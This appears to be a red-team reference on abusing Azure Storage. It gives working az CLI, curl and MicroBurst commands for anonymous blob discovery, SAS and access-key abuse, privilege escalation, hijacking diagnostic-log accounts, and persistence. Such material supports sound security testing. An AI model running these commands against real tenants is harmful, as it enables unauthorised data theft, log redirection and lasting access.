
# Cloud Azure Storage — Accounts, Blob, Shared Key & SAS Abuse

Queues, Service Bus, Event Grid & Tables → `references/messaging-events.md`; Databases & Azure Files → `references/databases-files.md`.

Scope/ROE and severity caveats: see `cloud-azure-methodology`. File-specific:
data-store access usually means direct exposure to customer/production data —
handle any blob/dump/queue read as sensitive evidence per the engagement's rules.
Visible and disruptive: making a container/`$web` public, regenerating storage/
CosmosDB/Service Bus keys (invalidates the old key for every consumer), resetting
a SQL/MySQL/PostgreSQL admin password, flipping public-network-access/firewall
rules, deleting queues/topics/tables/shares. Read-only first.

## Storage Accounts & Blob Storage

Storage Accounts are the umbrella resource behind Blob, Data Lake, Queue,
Table, and File services — each gets its own endpoint:

| Service | Endpoint |
|---|---|
| Blob | `https://<account>.blob.core.windows.net` |
| Blob container listing | `https://<account>.blob.core.windows.net/<container>?restype=container&comp=list` |
| Data Lake (HNS) | `https://<account>.dfs.core.windows.net` |
| Azure Files | `https://<account>.file.core.windows.net` |
| Queue | `https://<account>.queue.core.windows.net` |
| Table | `https://<account>.table.core.windows.net` |

Three access paths: **RBAC**
(Entra ID principal, `--auth-mode login`), **Access Keys** (full
account-wide access, the `az` CLI default), and **Shared Access Signatures**
(SAS — time-limited, permission-scoped URLs). Access keys and Shared
Key/SAS authentication can be disabled account-wide (`Enable storage
account key access`) to force RBAC-only access — check this setting before
assuming a leaked key still works.

### Enumeration

```bash
# Storage accounts and containers
az storage account list
az storage container list --account-name <acc>
az storage container show-permission --account-name <acc> -n <container>
az storage blob list --container-name <container> --account-name <acc>
az storage blob download --account-name <acc> --container-name <container> -n <blob> --file <path>

# Access keys (full account access)
az storage account keys list --account-name <acc>
az storage account show -n <acc> --query "{KeyPolicy:keyPolicy}"   # expiration policy?

# Static website / $web — publicAccess can read "null" via the blob API yet
# still be reachable over the region-specific static-site endpoint
az storage blob service-properties show --account-name <acc> --auth-mode login
az storage blob list --container-name '$web' --account-name <acc> --auth-mode login
az storage blob download -c '$web' --name iac/terraform.tfvars --file /dev/stdout --account-name <acc> --auth-mode login

# SFTP local users (requires hierarchical namespace / HNS)
az storage account local-user list --account-name <acc> --resource-group <rg>
az storage account local-user show --account-name <acc> --resource-group <rg> --name <user>
```

### Public / anonymous exposure

`allowBlobPublicAccess` (account-level) gates whether *any* container can be
made public; container-level `publicAccess` then decides how public:

```bash
# Which accounts even allow public containers?
az storage account list | jq -r '.[] | select(.properties.allowBlobPublicAccess==true) | .name'
az storage account show --name <acc> --query '{allow:properties.allowBlobPublicAccess, minTls:properties.minimumTlsVersion}'

# Which containers are actually public, and how?
az storage container list --account-name <acc> --query '[].{name:name, access:properties.publicAccess}'
```

- `"Blob"` — anonymous read, **name required, no listing**.
- `"Container"` — anonymous **list + read** of every blob.
- `null` — private, auth required.

Prove it unauthenticated:

```bash
# Container-level: full anonymous listing
curl "https://<acc>.blob.core.windows.net/<container>?restype=container&comp=list"
# Blob-level (either mode, name known)
curl "https://<acc>.blob.core.windows.net/<container>/<blob>"
```

**Discovery at scale** (unauthenticated, no target account known yet):
generate name permutations from company/product names and brute-force them —
`Invoke-EnumerateAzureBlobs.ps1` / `Invoke-EnumerateAzureSubDomains` (both
part of NetSPI's MicroBurst) drive this off a wordlist and check every hit
for open listing:

```powershell
Import-Module .\MicroBurst\MicroBurst.psm1
Invoke-EnumerateAzureBlobs -Base corp
# https://corpcommon.blob.core.windows.net/secrets?restype=container&comp=list
# -> <Name>ssh_info.json</Name> -> fetch https://corpcommon.blob.core.windows.net/secrets/ssh_info.json

Invoke-EnumerateAzureSubDomains -Base corp -Verbose   # sweeps storage + other azure subdomains
```
Use Microsoft Azure Storage Explorer as
a GUI once any credential (RBAC, key, or SAS) is in hand.

### Shared Key & SAS abuse

**Shared Key** signs a request with the account key directly (default `az`
CLI behavior unless `--auth-mode login` is passed):
```
Authorization: SharedKey <account>:<base64-hmac-of-canonicalized-request>
```
Blob/Queue/File and Table services sign slightly different string layouts;
a "Lite" variant exists for both. A leaked access key is equivalent to full
account takeover regardless of RBAC — see privesc below.

**SAS (Shared Access Signature)** grants scoped, time-limited access
without the account key itself:

- **User delegation SAS** — signed by an Entra ID principal's token,
  blob/Data-Lake only, revocable, and cannot exceed the signing principal's
  own permissions (no privesc via over-scoping).
- **Service SAS** — signed with an access key, scoped to one service;
  invalidated by key rotation.
- **Account SAS** — signed with an access key, spans Blob/Queue/Table/File
  and can include service-level operations.

```bash
# Generate SAS with an access key
az storage container generate-sas --permissions acdefilmrtwxy --expiry 2024-12-31T23:59:00Z \
  --account-name <acc> -n <container>

# Generate a user-delegation SAS (bounded by the caller's own RBAC grants)
az storage container generate-sas --permissions acdefilmrtwxy --expiry 2024-12-31T23:59:00Z \
  --account-name <acc> --as-user --auth-mode login -n <container>

# Account-wide SAS across services
az storage account generate-sas --expiry 2024-12-31T23:59:00Z --account-name <acc> \
  --services qt --resource-types sco --permissions acdfilrtuwxy

# Use one
az storage blob show --account-name <acc> --container-name <container> \
  --sas-token 'se=...&sp=racwdxyltfmei&sv=...&sr=c&sig=...' --name 'file.txt'
```
A leaked SAS URL looks like
`https://<acc>.blob.core.windows.net/<container>?sp=r&st=...&se=...&sig=...`
— `sp` is permissions, `se` is expiry, `sig` is the signature. Treat any one
found in logs, repos, or tickets as a live credential until `se` passes (or
the account key backing a service/account SAS is rotated).

### Privilege escalation

| Permission | Abuse |
|---|---|
| `Microsoft.Storage/storageAccounts/listkeys/action` | List account access keys — full read/write account takeover. |
| `Microsoft.Storage/storageAccounts/regenerateKey/action` | Rotate a key and receive both the new and still-valid other key in the response. |
| `Microsoft.Storage/storageAccounts/write` | Rewrite network rules (e.g. `--default-action Allow`, add an IP) to defeat firewall restrictions. |
| `…/blobServices/containers/immutabilityPolicies/write`\|`/delete` | Modify or remove immutability (WORM) policies — blocked only if the policy is in locked state. |
| `…/storageAccounts/localusers/write` (+`/read`) | Create or **overwrite** an HNS local user (no existing-user check) with chosen permission scope and SSH-key/password auth — SFTP access into the account. |
| `…/localusers/regeneratePassword/action` | Mint a fresh SFTP/local-user password. |
| `…/restoreBlobRanges/action` + `containers/read` + account `read`/`listKeys` | Undelete a soft-deleted container or blob — recover data meant to be gone. |
| `…/fileServices/shares/restore/action` + account `read` | Same, for a soft-deleted file share. |

```bash
az storage account keys list --account-name <acc>
az storage account keys renew --account-name <acc> --key key2
az storage account update --name <acc> --default-action Allow
az storage account local-user create --account-name <acc> --resource-group <rg> \
  --name <local-user> --permission-scope permissions=rwdl service=blob resource-name=<container> \
  --home-directory <dir> --has-ssh-key false
sftp <acc>.<local-user>@<acc>.blob.core.windows.net   # regenerated password or SSH key
az storage container restore --account-name <acc> --name <container> --deleted-version <ver>
az storage blob undelete --account-name <acc> --container-name <container> --name "file.txt"
```

### Post-exploitation & persistence

```bash
# Read / write / delete blobs (needs blobs/read, /write, /delete respectively)
az storage blob list --account-name <acc> --container-name <container> --auth-mode login
az storage blob upload --account-name <acc> --container-name <container> --file /tmp/up.txt --auth-mode login --overwrite
```
Write access can be an escalation path in itself if the overwritten blob is
consumed as code or config downstream (site assets, CI artifacts, IaC
variable files).

**Storage-account-name takeover of diagnostic exports** — account names are
globally unique. If a target keeps writing Azure Monitor diagnostic
logs/metrics to a named account, deleting that account (needs
`storageAccounts/delete`, even without rights to touch the diagnostic
setting itself) and recreating the same name in an attacker subscription in
the same tenant can silently redirect future telemetry — subject to soft-delete/
recovery-window restrictions on name reuse.

```bash
az monitor diagnostic-settings list --resource <RESOURCE_ID> --query '[].{name:name,storageAccountId:storageAccountId}'
az storage account delete --name <acc> --resource-group <rg>
az storage account create --name <acc> --resource-group <attacker-rg> --location <loc> --sku Standard_LRS
```
Detect/mitigate: alert on deletion of any storage account referenced by a
diagnostic setting, and restrict `storageAccounts/delete` tightly on
logging-destination accounts.

**Persistence**: hold onto access keys (don't rotate them out from under
yourself); generate a long-lived service/account SAS (user-delegation SAS
tops out at 7 days); flip container/blob **delete-retention** policies on to
buy a recovery window over data that "should" be gone:
```bash
az storage account blob-service-properties update --account-name <acc> \
  --enable-container-delete-retention true --container-delete-retention-days 100
```
